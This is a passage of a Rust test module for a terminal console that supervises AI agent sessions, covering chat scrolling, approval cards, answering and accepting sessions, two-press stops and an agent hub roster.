    /// that pushed the selected card off screen leaves the selection pointing at
    /// it; answering blind would approve rows that were never read. The first
    /// press brings the card back and says so, the second decides.
    #[test]
    fn y_and_n_refuse_a_card_that_is_off_screen() {
        let mut hooks = long_chat();
        // A pending card at the very top, far above a window following the end.
        hooks
            .snapshot
            .timeline
            .insert(0, card("old", CardState::Pending));
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        // Follow the end, so the card at the top is off screen.
        panel.follow_chat();
        panel.card_sel = Some("old".to_string());
        refresh(&mut panel, W, H);
        assert!(panel.card_hidden, "the fixture must hide the card");

        press(Key::Approve, &mut panel, &mut hooks);
        assert!(
            hooks.decided.is_empty(),
            "an off-screen card must not be approved blind"
        );
        assert_eq!(
            panel.hint.as_deref(),
            Some(crate::text::card_out_of_view().as_str())
        );
        // The press pinned the card, so the next frame brings it into view.
        refresh(&mut panel, W, H);
        assert!(!panel.card_hidden, "the card was scrolled into view");

        press(Key::Approve, &mut panel, &mut hooks);
        assert_eq!(hooks.decided, vec![("old".to_string(), true)]);
    }

    #[test]
    fn deciding_a_card_returns_to_the_newest_chat_row() {
        let mut hooks = long_chat();
        hooks
            .snapshot
            .timeline
            .insert(0, card("old", CardState::Pending));
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        panel.card_sel = Some("old".to_string());
        refresh(&mut panel, W, H);
        assert!(!panel.card_hidden);
        assert!(panel.card_pin);

        press(Key::Approve, &mut panel, &mut hooks);

        assert_eq!(hooks.decided, vec![("old".to_string(), true)]);
        assert!(!panel.card_pin);
        assert_eq!(panel.chat_scroll, 0);
        assert!(!panel.free_scroll);
        let chat = layout(&panel, W, H).chat;
        assert_eq!(chat.scrolled, 0);
        assert!(chat.newest_message.is_some());
    }

    /// A browsing window must not drift when the timeline appends: the row
    /// being read stays at the same screen row. The refresh after an append
    /// compensates by the growth.
    #[test]
    fn an_appended_line_does_not_move_the_row_being_read() {
        let mut hooks = long_chat();
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        press(Key::Up, &mut panel, &mut hooks);
        press(Key::Up, &mut panel, &mut hooks);
        press(Key::Up, &mut panel, &mut hooks);
        let top_before = layout(&panel, W, H).chat.start;
        assert!(panel.free_scroll, "the fixture must be browsing");

        // A line arrives and the loop refreshes, exactly as the incremental
        // event path does.
        panel.snapshot.timeline.push(TimelineItem::Message {
            who: Who::Sup,
            text: "appended".to_string(),
            at: "14:06".to_string(),
        });
        refresh(&mut panel, W, H);
        let top_after = layout(&panel, W, H).chat.start;
        assert_eq!(
            top_after, top_before,
            "the row being read must not move when a line is appended"
        );
    }

    /// Following the end is not browsing: an appended line keeps the window at
    /// the newest row rather than banking a scroll that freezes it.
    #[test]
    fn an_appended_line_keeps_following_the_end() {
        let mut hooks = long_chat();
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        assert_eq!(panel.chat_scroll, 0);
        panel.snapshot.timeline.push(TimelineItem::Message {
            who: Who::Sup,
            text: "appended".to_string(),
            at: "14:06".to_string(),
        });
        refresh(&mut panel, W, H);
        assert_eq!(panel.chat_scroll, 0, "the live end stays pinned");
        assert!(!panel.free_scroll);
    }

    /// A card arriving must not move a browsing window: only `[`/`]` and
    /// entering CHAT pin it, and neither happens on an ordinary snapshot.
    #[test]
    fn a_card_arriving_does_not_move_a_browsing_window() {
        let mut hooks = long_chat();
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        press(Key::Up, &mut panel, &mut hooks);
        let top_before = layout(&panel, W, H).chat.start;
        assert!(panel.free_scroll);

        // A new pending card arrives; the snapshot re-anchors the selection
        // onto it, but nothing pins the view.
        panel
            .snapshot
            .timeline
            .push(card("new", CardState::Pending));
        panel.apply_snapshot(panel.snapshot.clone());
        refresh(&mut panel, W, H);
        assert_eq!(panel.card_sel.as_deref(), Some("new"));
        let top_after = layout(&panel, W, H).chat.start;
        assert_eq!(
            top_after, top_before,
            "a card arriving must not move the window the person is reading"
        );
    }

    /// `[`/`]` ask to see the card, so it is brought into view even when it is
    /// above the fold — the one case a selection may move the window.
    #[test]
    fn stepping_the_card_scrolls_it_into_view() {
        let mut hooks = long_chat();
        hooks
            .snapshot
            .timeline
            .insert(0, card("old", CardState::Pending));
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        panel.follow_chat();
        panel.card_sel = None;
        refresh(&mut panel, W, H);
        assert!(layout(&panel, W, H).chat.card_hidden || panel.card_sel.is_none());

        press(Key::NextCard, &mut panel, &mut hooks);
        assert_eq!(panel.card_sel.as_deref(), Some("old"));
        let geom = layout(&panel, W, H).chat;
        assert!(geom.scrolled > 0, "the card must be scrolled into view");
        assert!(!geom.card_hidden, "and it must be fully on screen");
    }

    /// `End`/`G` return to the newest row from any scroll, so the live end is
    /// always one key away.
    #[test]
    fn end_returns_to_the_newest_row() {
        let mut hooks = long_chat();
        let mut panel = start(&mut hooks);
        panel.focus_chat();
        press(Key::PageUp, &mut panel, &mut hooks);
        assert!(panel.chat_scroll > 0);
        press(Key::End, &mut panel, &mut hooks);
        assert_eq!(panel.chat_scroll, 0);
        assert!(!panel.free_scroll);
        press(Key::PageUp, &mut panel, &mut hooks);
        press(Key::Char('G'), &mut panel, &mut hooks);
        assert_eq!(panel.chat_scroll, 0, "G is End in CHAT");
    }

    // ── Agent Hub ───────────────────────────────────────────────────────────

    /// A roster of three agents in three lifecycle states, so the hub's
    /// per-state rules (revive, stop) can each be exercised.
    fn roster() -> FakeHooks {
        let mut hooks = busy();
        hooks.snapshot.sessions = vec![
            SessionRow {
                id: "s1".to_string(),
                backend: "aish".to_string(),
                task: "① backup".to_string(),
                state: SessionState::Running,
                ctx_percent: 0.4,
                tools: vec![crate::state::ToolCallRow {
                    name: "read_file".to_string(),
                    ok: Some(true),
                    at: "14:05".to_string(),
                }],
                tool: "read_file".to_string(),
                idle: String::new(),
            },
            SessionRow {
                id: "s2".to_string(),
                backend: "aish".to_string(),
                task: "② rotate".to_string(),
                state: SessionState::Done,
                ctx_percent: 0.12,
                tools: Vec::new(),
                tool: String::new(),
                idle: String::new(),
            },
            SessionRow {
                id: "s3".to_string(),
                backend: String::new(),
                task: "③ verify".to_string(),
                state: SessionState::Idle,
                ctx_percent: 0.0,
                tools: Vec::new(),
                tool: String::new(),
                idle: String::new(),
            },
        ];
        hooks
    }

    /// The roster plus one row parked on a question and one awaiting review:
    /// the `a` key's two targets.
    fn waiters() -> FakeHooks {
        let mut hooks = roster();
        hooks.snapshot.sessions.push(SessionRow {
            id: "s4".to_string(),
            backend: "aish".to_string(),
            task: "④ release".to_string(),
            state: SessionState::Answer,
            ctx_percent: 0.3,
            tools: Vec::new(),
            tool: String::new(),
            idle: String::new(),
        });
        hooks.snapshot.sessions.push(SessionRow {
            id: "s5".to_string(),
            backend: "aish".to_string(),
            task: "⑤ deploy".to_string(),
            state: SessionState::Review,
            ctx_percent: 0.5,
            tools: Vec::new(),
            tool: String::new(),
            idle: String::new(),
        });
        hooks
    }

    /// `a` on a `◆ 等回答` row opens the answer composer; what is typed goes
    /// to `answer_session` and not to the supervisor conversation.
    #[test]
    fn a_answers_a_session_waiting_on_a_question() {
        let mut hooks = waiters();
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s4".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        assert_eq!(panel.answering.as_deref(), Some("s4"));
        assert!(hooks.answered.is_empty(), "the composer opens first");
        assert_eq!(panel.draft, "", "the answer starts empty");

        type_str("main branch", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(
            hooks.answered,
            vec![("s4".to_string(), "main branch".to_string())]
        );
        assert!(panel.answering.is_none(), "the composer closes on send");
        assert_eq!(panel.draft, "", "the draft is consumed by the answer");
    }

    /// Esc closes the answer composer without sending, and the ordinary
    /// composer keeps its own draft untouched.
    #[test]
    fn esc_closes_the_answer_composer_without_sending() {
        let mut hooks = waiters();
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s4".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        type_str("wrong window", &mut panel, &mut hooks);
        press(Key::Cancel, &mut panel, &mut hooks);
        assert!(panel.answering.is_none());
        assert!(hooks.answered.is_empty(), "Esc never sends");
        assert_eq!(panel.draft, "", "the aborted answer is dropped");
    }

    /// Enter on the answer composer with nothing typed says so instead of
    /// sending an empty answer.
    #[test]
    fn an_empty_answer_is_not_sent() {
        let mut hooks = waiters();
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s4".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(hooks.answered.is_empty());
        assert!(panel.answering.is_none(), "the composer closes either way");
    }

    /// `a` on a `◆ 待验收` row accepts the finished work in one press: the
    /// review is a decision the person has already read.
    #[test]
    fn a_accepts_a_session_awaiting_review() {
        let mut hooks = waiters();
        hooks.criteria = Some(3);
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s5".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        assert_eq!(hooks.accepted, vec!["s5".to_string()]);
        assert!(panel.answering.is_none(), "accepting opens no composer");
        // The reply names the work and how many criteria it promised: the
        // ticket row said only `◆ 待验收`, which is what left the person
        // accepting a job they could not name.
        let hint = panel
            .hint
            .as_deref()
            .expect("the acceptance names the work");
        assert!(hint.contains("s5"), "the row id: {hint:?}");
        assert!(hint.contains("deploy"), "the work: {hint:?}");
        assert!(hint.contains('3'), "the criterion count: {hint:?}");
        assert!(hint.contains("验收标准"), "the contract: {hint:?}");
    }

    /// The count is the ticket's contract; when the host cannot report one the
    /// line says so rather than printing a made-up zero.
    #[test]
    fn a_review_row_without_a_reported_count_says_so() {
        let mut hooks = waiters();
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s5".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        assert_eq!(hooks.accepted, vec!["s5".to_string()]);
        let hint = panel.hint.as_deref().expect("a line");
        assert!(hint.contains("s5"), "{hint:?}");
        assert!(hint.contains("未上报"), "no invented count: {hint:?}");
    }

    /// `a` on a running or idle session has nothing to act on, and says so
    /// instead of opening a composer that could only be refused later.
    #[test]
    fn a_on_a_running_session_says_so() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s1".to_string());

        press(Key::Answer, &mut panel, &mut hooks);
        assert!(hooks.answered.is_empty());
        assert!(hooks.accepted.is_empty());
        assert!(panel.answering.is_none());
        assert!(
            panel.hint.is_some(),
            "the refusal is said: {:?}",
            panel.hint
        );
    }

    #[test]
    fn the_hub_opens_on_the_selected_side_row() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        panel.side_sel = Some("s2".to_string());
        press(Key::OpenHub, &mut panel, &mut hooks);
        let hub = panel.hub.as_ref().expect("the hub is open");
        assert_eq!(hub.selected.as_deref(), Some("s2"));
        assert_eq!(hub.screen, crate::hub::HubScreen::Roster);
    }

    #[test]
    fn the_hub_opens_on_the_first_agent_without_a_side_selection() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        assert_eq!(
            panel.hub.as_ref().and_then(|hub| hub.selected.clone()),
            Some("s1".to_string())
        );
    }

    #[test]
    fn the_hub_roster_moves_and_clamps() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Down, &mut panel, &mut hooks);
        assert_eq!(panel.hub.as_ref().unwrap().selected.as_deref(), Some("s2"));
        press(Key::Char('j'), &mut panel, &mut hooks);
        assert_eq!(panel.hub.as_ref().unwrap().selected.as_deref(), Some("s3"));
        press(Key::Down, &mut panel, &mut hooks);
        assert_eq!(
            panel.hub.as_ref().unwrap().selected.as_deref(),
            Some("s3"),
            "the last row is the floor"
        );
        press(Key::Home, &mut panel, &mut hooks);
        assert_eq!(panel.hub.as_ref().unwrap().selected.as_deref(), Some("s1"));
    }

    #[test]
    fn enter_opens_the_detail_and_esc_returns_with_the_selection() {
        let mut hooks = roster();
        hooks.output = vec!["line one".to_string(), "line two".to_string()];
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        {
            let hub = panel.hub.as_ref().expect("still open");
            assert_eq!(hub.screen, crate::hub::HubScreen::Detail);
            assert_eq!(hub.output, vec!["line one", "line two"]);
            assert_eq!(hub.output_id.as_deref(), Some("s2"));
        }
        press(Key::Cancel, &mut panel, &mut hooks);
        {
            let hub = panel.hub.as_ref().expect("back on the roster");
            assert_eq!(hub.screen, crate::hub::HubScreen::Roster);
            assert_eq!(
                hub.selected.as_deref(),
                Some("s2"),
                "Esc keeps the selection"
            );
        }
        press(Key::Cancel, &mut panel, &mut hooks);
        assert!(panel.hub.is_none(), "the second Esc closes the hub");
    }

    #[test]
    fn the_hub_swallows_keys_meant_for_the_console() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Approve, &mut panel, &mut hooks);
        press(Key::NextCard, &mut panel, &mut hooks);
        assert!(hooks.decided.is_empty(), "y must not decide a card");
        assert!(panel.draft.is_empty(), "and must not type either");
        assert!(panel.hub.is_some());
    }

    #[test]
    fn revive_and_stop_follow_the_lifecycle() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);

        // s1 is running: `r` is refused locally, `x` arms a stop.
        press(Key::Char('r'), &mut panel, &mut hooks);
        assert!(hooks.revived.is_empty(), "a running turn is not revived");
        assert!(panel
            .hint
            .as_deref()
            .is_some_and(|h| h.contains("正在运行")));
        press(Key::Stop, &mut panel, &mut hooks);
        assert_eq!(
            panel.hub.as_ref().unwrap().confirm_stop.as_deref(),
            Some("s1")
        );
        press(Key::Stop, &mut panel, &mut hooks);
        assert_eq!(hooks.stopped, vec!["s1".to_string()]);

        // s2 is done: `r` revives it; `x` is refused.
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Stop, &mut panel, &mut hooks);
        assert!(panel.hub.as_ref().unwrap().confirm_stop.is_none());
        press(Key::Char('r'), &mut panel, &mut hooks);
        assert_eq!(hooks.revived, vec!["s2".to_string()]);

        // s3 is idle: `r` revives it, `x` is refused.
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Stop, &mut panel, &mut hooks);
        assert!(panel.hub.as_ref().unwrap().confirm_stop.is_none());
        press(Key::Char('r'), &mut panel, &mut hooks);
        assert_eq!(hooks.revived.len(), 2, "an idle session revives");
    }

    #[test]
    fn stop_needs_two_presses() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Stop, &mut panel, &mut hooks);
        assert!(hooks.stopped.is_empty(), "the first press only arms");
        assert_eq!(
            panel.hub.as_ref().unwrap().confirm_stop.as_deref(),
            Some("s1")
        );
        press(Key::Stop, &mut panel, &mut hooks);
        assert_eq!(hooks.stopped, vec!["s1".to_string()]);
        assert!(panel.hub.as_ref().unwrap().confirm_stop.is_none());
    }

    #[test]
    fn the_filter_narrows_the_roster_and_esc_clears_it() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Char('/'), &mut panel, &mut hooks);
        assert!(panel.hub.as_ref().unwrap().filtering);
        type_str("rot", &mut panel, &mut hooks);
        {
            let hub = panel.hub.as_ref().unwrap();
            assert_eq!(hub.filter, "rot");
            assert_eq!(hub.selected.as_deref(), Some("s2"));
        }
        // Enter leaves filter mode but keeps the filter.
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(!panel.hub.as_ref().unwrap().filtering);
        assert_eq!(panel.hub.as_ref().unwrap().filter, "rot");
        // Esc clears the filter before closing the hub.
        press(Key::Cancel, &mut panel, &mut hooks);
        assert!(panel.hub.as_ref().unwrap().filter.is_empty());
        assert!(panel.hub.is_some());
        press(Key::Cancel, &mut panel, &mut hooks);
        assert!(panel.hub.is_none());
    }

    #[test]
    fn a_vanished_agent_hands_the_cursor_to_its_neighbour() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Down, &mut panel, &mut hooks);
        assert_eq!(panel.hub.as_ref().unwrap().selected.as_deref(), Some("s2"));

        // s2 finishes and leaves the roster: the cursor takes the row that
        // slid into its slot, not the top of the list.
        let mut fresh = hooks.snapshot();
        fresh.sessions.retain(|row| row.id != "s2");
        panel.apply_snapshot(fresh);
        assert_eq!(
            panel.hub.as_ref().unwrap().selected.as_deref(),
            Some("s3"),
            "the cursor follows its slot"
        );
    }

    #[test]
    fn an_empty_roster_falls_back_to_the_roster_screen() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(
            panel.hub.as_ref().unwrap().screen,
            crate::hub::HubScreen::Detail
        );
        let mut fresh = hooks.snapshot();
        fresh.sessions.clear();
        panel.apply_snapshot(fresh);
        let hub = panel.hub.as_ref().unwrap();
        assert!(hub.selected.is_none());
        assert_eq!(
            hub.screen,
            crate::hub::HubScreen::Roster,
            "a detail for a vanished agent has nothing to show"
        );
    }

    /// `⏎` on a SESSIONS row opens the hub's full-screen detail, not the small
    /// overlay: the overlay cannot show a worker's live output.
    #[test]
    fn enter_on_a_side_session_opens_the_hub_detail() {
        let mut hooks = roster();
        hooks.output = vec!["live line".to_string()];
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("s2".to_string());
        press(Key::Submit, &mut panel, &mut hooks);
        let hub = panel.hub.as_ref().expect("the hub opened");
        assert_eq!(hub.screen, crate::hub::HubScreen::Detail);
        assert_eq!(hub.selected.as_deref(), Some("s2"));
        assert_eq!(hub.output, vec!["live line".to_string()]);
        assert_eq!(hub.output_id.as_deref(), Some("s2"));
        assert!(panel.detail.is_none(), "not the small overlay");
    }

    #[test]
    fn opening_the_detail_pulls_the_structured_blocks_too() {
        let mut hooks = roster();
        hooks.blocks = vec![aish_core::OutputBlock {
            kind: aish_core::BlockKind::Thinking,
            text: "weighing the risk".to_string(),
            tool: String::new(),
            ok: None,
            at: 0,
        }];
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        let hub = panel.hub.as_ref().expect("the detail opened");
        assert_eq!(hub.blocks.len(), 1, "the block ring is read at open");
        assert_eq!(hub.blocks[0].text, "weighing the risk");
    }

    /// The fast tick re-reads the ring and reports a change; a ring that has
    /// not moved reports nothing, so an idle worker does not repaint.
    #[test]
    fn the_fast_tick_follows_the_block_ring() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        press(Key::OpenHub, &mut panel, &mut hooks);
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(
            !refresh_hub_output(&mut panel, &hooks),
            "nothing changed yet"
        );

        hooks.blocks.push(aish_core::OutputBlock {
            kind: aish_core::BlockKind::ToolCall,
            text: "rotate --dry-run".to_string(),
            tool: "bash".to_string(),
            ok: None,
            at: 0,
        });
        assert!(
            refresh_hub_output(&mut panel, &hooks),
            "a new block is a change"
        );
        assert_eq!(panel.hub.as_ref().unwrap().blocks.len(), 1);
        assert!(
            !refresh_hub_output(&mut panel, &hooks),
            "the same ring is not a change"
        );
    }

    /// Only an open inspector on a running agent is polled fast: a settled row
    /// produces no new transcript, and no inspector produces nothing at all.
    #[test]
    fn only_a_running_agent_with_an_open_inspector_is_live() {
        let mut hooks = roster();
        let mut panel = start(&mut hooks);
        assert!(!hub_live(&panel), "no hub, nothing live");

        press(Key::OpenHub, &mut panel, &mut hooks);
        assert!(!hub_live(&panel), "the roster alone reads no transcript");
        press(Key::Down, &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        let id = panel.hub.as_ref().unwrap().selected.clone().unwrap();
        let running = panel
            .snapshot
            .sessions
            .iter()
            .find(|row| row.id == id)
            .unwrap()
            .state
            == SessionState::Running;
        assert_eq!(hub_live(&panel), running);

        // A settled row stops the fast tick even with the inspector open.
        let Some(target) = panel.hub.as_ref().unwrap().selected.clone() else {
            return;
        };
        let mut fresh = hooks.snapshot();
        for row in &mut fresh.sessions {
            if row.id == target {
                row.state = SessionState::Done;
            }
        }
        panel.apply_snapshot(fresh);
        assert!(!hub_live(&panel), "a done agent produces nothing new");
    }

    /// An AGENDA row is a ticket id; `⏎` lands on the agent working it.
    #[test]
    fn enter_on_an_agenda_row_opens_the_agent_working_it() {
        let mut hooks = roster();
        hooks.snapshot.agenda = vec![crate::state::AgendaItem {
            id: "tk-plan-abc".to_string(),
            n: "②".to_string(),
            title: "rotate".to_string(),
            session: "s2".to_string(),
            state: crate::state::AgendaState::Run,
            dep: String::new(),
            dep_met: false,
            progress: None,
            priority: 0,
        }];
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("tk-plan-abc".to_string());
        press(Key::Submit, &mut panel, &mut hooks);
        let hub = panel.hub.as_ref().expect("the hub opened");
        assert_eq!(hub.screen, crate::hub::HubScreen::Detail);
        assert_eq!(hub.selected.as_deref(), Some("s2"));
    }

    /// The other sections keep the overlay: only agent rows are the hub's.
    #[test]
    fn enter_on_a_watch_row_keeps_the_overlay() {
        let mut hooks = roster();
        hooks.snapshot.watch = vec![crate::state::WatchRow {
            id: "w1".to_string(),
            name: "disk /".to_string(),
            value: "71%".to_string(),
            history: Vec::new(),
            bad: false,
            note: String::new(),
            at: "14:05".to_string(),
        }];
        hooks.detail = Some(Detail::row("监视 · disk /", &[("当前", "71%")]));
        let mut panel = start(&mut hooks);
        panel.focus = Focus::Side;
        panel.side_sel = Some("w1".to_string());
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(panel.hub.is_none(), "a watch row is not an agent");
        assert!(panel.detail.is_some());
    }

    #[test]
    fn ctrl_s_and_alt_a_open_the_hub() {
        let ctrl_s = KeyEvent::new(KeyCode::Char('s'), KeyModifiers::CONTROL);
        assert_eq!(Key::from_key_event(ctrl_s), Key::OpenHub);
        let alt_a = KeyEvent::new(KeyCode::Char('a'), KeyModifiers::ALT);
        assert_eq!(Key::from_key_event(alt_a), Key::OpenHub);
    }

    /// A narrow terminal (80 columns) is below `SPLIT_MIN_WIDTH`, so the hub
    /// draws one column and `Tab` swaps the inspector in and out.
    #[test]
    fn tab_swaps_the_narrow_inspector() {
        const NARROW: u16 = 80;
        let mut hooks = roster();
        let mut panel = Panel::default();
        panel.apply_snapshot(hooks.snapshot());
        refresh(&mut panel, NARROW, H);
        let narrow = |key: Key, panel: &mut Panel, hooks: &mut FakeHooks| {
            apply_key(key, panel, hooks, NARROW, H)
        };
        narrow(Key::OpenHub, &mut panel, &mut hooks);
        assert!(!panel.hub.as_ref().unwrap().narrow_detail, "roster first");
        narrow(Key::Next, &mut panel, &mut hooks);
        assert!(panel.hub.as_ref().unwrap().narrow_detail, "Tab shows it");
        narrow(Key::Next, &mut panel, &mut hooks);
        assert!(!panel.hub.as_ref().unwrap().narrow_detail, "Tab hides it");
    }
}
